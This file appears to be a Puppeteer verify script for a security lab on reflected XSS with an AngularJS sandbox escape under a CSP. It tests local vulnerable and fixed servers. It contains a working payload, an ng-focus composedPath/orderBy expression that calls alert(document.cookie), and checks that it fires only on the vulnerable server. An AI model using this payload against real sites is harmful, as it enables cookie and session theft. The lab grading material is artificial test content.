/*
 * Verify script for: "Reflected XSS with AngularJS sandbox escape and CSP" (EXPERT)
 *
 * Uses Puppeteer (headless Chrome) because the exploit relies on:
 *   - AngularJS expression evaluation (needs a real browser)
 *   - $event.composedPath() (Chrome-specific API)
 *   - CSP enforcement (needs a real browser)
 *
 * Checks:
 *   1. Vulnerable server (port 5000): exploit fires alert(document.cookie)
 *   2. Secure server (port 5001): exploit does NOT fire alert
 *   3. Normal page (no exploit) on vulnerable server: no alert
 *   4. CSP header is present on vulnerable server
 *
 * NOTE: On AngularJS 1.4.8 the exploit fires alert in an infinite loop
 * (orderBy iterates over composedPath repeatedly). We accept dialogs
 * continuously and capture the first alert message, then navigate away
 * to stop the loop.
 */

const puppeteer = require('puppeteer');

const VULN_URL = 'http://localhost:5000';
const SECURE_URL = 'http://localhost:5001';

// Exploit payload (URL-encoded search parameter)
// Decoded: <input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
// The #x fragment auto-focuses the input element, triggering ng-focus.
const EXPLOIT_SEARCH = encodeURIComponent(
    '<input id=x ng-focus=$event.composedPath()|orderBy:\'(z=alert)(document.cookie)\'>'
);

let passed = 0;
let failed = 0;

function check(name, condition, detail) {
    if (condition) {
        console.log(`[OK]   ${name}${detail ? ' -- ' + detail : ''}`);
        passed++;
    } else {
        console.log(`[FAIL] ${name}${detail ? ' -- ' + detail : ''}`);
        failed++;
    }
}

async function testVulnerable(browser) {
    console.log('\n=== Testing VULNERABLE server (port 5000) ===');

    const page = await browser.newPage();

    // Capture alert dialogs -- the exploit fires alert in a loop on 1.4.8,
    // so we accept them continuously and record the first message.
    // We use a flag to stop accepting once we navigate away.
    let firstAlert = null;
    let alertCount = 0;
    let pageActive = true;
    page.on('dialog', async (dialog) => {
        alertCount++;
        if (firstAlert === null) {
            firstAlert = dialog.message();
        }
        try {
            if (pageActive) {
                await dialog.accept();
            }
        } catch (e) {
            // Page may have been closed/navigated -- ignore
        }
    });

    // Navigate to exploit URL -- use 'domcontentloaded' because the infinite
    // alert loop prevents 'networkidle0' from ever resolving.
    const exploitUrl = `${VULN_URL}/?search=${EXPLOIT_SEARCH}#x`;
    console.log(`Navigating to exploit URL...`);
    await page.goto(exploitUrl, { waitUntil: 'domcontentloaded', timeout: 15000 });

    // Wait for at least one alert to fire (the loop fires them rapidly)
    await new Promise(r => setTimeout(r, 2000));

    check('alert() was called on vulnerable server', firstAlert !== null,
        firstAlert ? `message="${firstAlert}" (${alertCount} alerts total)` : 'no alert fired');

    if (firstAlert !== null) {
        check('alert message contains document.cookie value',
            firstAlert.includes('session=test-session-token-12345'),
            `got: "${firstAlert}"`);
    }

    // Stop accepting dialogs and close the page to break the alert loop
    pageActive = false;
    await page.close();

    // Check CSP header on a fresh page
    const page2 = await browser.newPage();
    const response = await page2.goto(`${VULN_URL}/`, { waitUntil: 'domcontentloaded' });
    const cspHeader = response.headers()['content-security-policy'];
    check('CSP header is present', cspHeader !== undefined,
        cspHeader || 'missing');
    check("CSP is script-src 'self'", cspHeader === "script-src 'self'",
        cspHeader || '');

    // Check that the reflected payload appears in the HTML
    const search = encodeURIComponent('<input id=x ng-focus=test>');
    await page2.goto(`${VULN_URL}/?search=${search}`, { waitUntil: 'domcontentloaded' });
    const bodyText = await page2.evaluate(() => document.body.innerHTML);
    check('Exploit payload is reflected in HTML',
        bodyText.includes('ng-focus') || bodyText.includes('composedPath'),
        'payload found in page');

    await page2.close();
}

async function testSecure(browser) {
    console.log('\n=== Testing SECURE server (port 5001) ===');

    const page = await browser.newPage();

    let alertMessage = null;
    page.on('dialog', async (dialog) => {
        alertMessage = dialog.message();
        await dialog.accept();
    });

    // Navigate to exploit URL on secure server
    const exploitUrl = `${SECURE_URL}/?search=${EXPLOIT_SEARCH}#x`;
    console.log(`Navigating to exploit URL on secure server...`);
    await page.goto(exploitUrl, { waitUntil: 'domcontentloaded', timeout: 15000 });
    await new Promise(r => setTimeout(r, 2000));

    check('alert() was NOT called on secure server', alertMessage === null,
        alertMessage ? `unexpected alert: "${alertMessage}"` : 'correct, no alert');

    // Verify the search param is HTML-escaped (shows as text, not rendered as HTML)
    const bodyText = await page.evaluate(() => document.body.innerHTML);
    check('Search param is HTML-escaped on secure server',
        bodyText.includes('&lt;input') || bodyText.includes('&amp;'),
        'escaped HTML found');

    await page.close();
}

async function testNormal(browser) {
    console.log('\n=== Testing NORMAL page (no exploit) on vulnerable server ===');

    const page = await browser.newPage();

    let alertMessage = null;
    page.on('dialog', async (dialog) => {
        alertMessage = dialog.message();
        await dialog.accept();
    });

    await page.goto(`${VULN_URL}/`, { waitUntil: 'domcontentloaded', timeout: 15000 });
    await new Promise(r => setTimeout(r, 1000));

    check('No alert on normal page', alertMessage === null);

    const title = await page.title();
    check('Page title is "Search"', title === 'Search', `got: "${title}"`);

    await page.close();
}

(async () => {
    console.log('=== Lab: Reflected XSS with AngularJS sandbox escape and CSP (EXPERT) ===');
    console.log('Using Puppeteer (headless Chrome) for browser-accurate testing\n');

    const browser = await puppeteer.launch({
        headless: 'new',
        args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage'],
    });

    try {
        await testVulnerable(browser);
        await testSecure(browser);
        await testNormal(browser);
    } catch (err) {
        console.error(`\n[ERROR] ${err.message}`);
        failed++;
    } finally {
        await browser.close();
    }

    console.log(`\n========================================`);
    console.log(`RESULT: ${failed === 0 ? 'SOLVED' : 'FAILED'} (${passed} passed, ${failed} failed)`);
    console.log(`========================================`);
    process.exit(failed > 0 ? 1 : 0);
})();
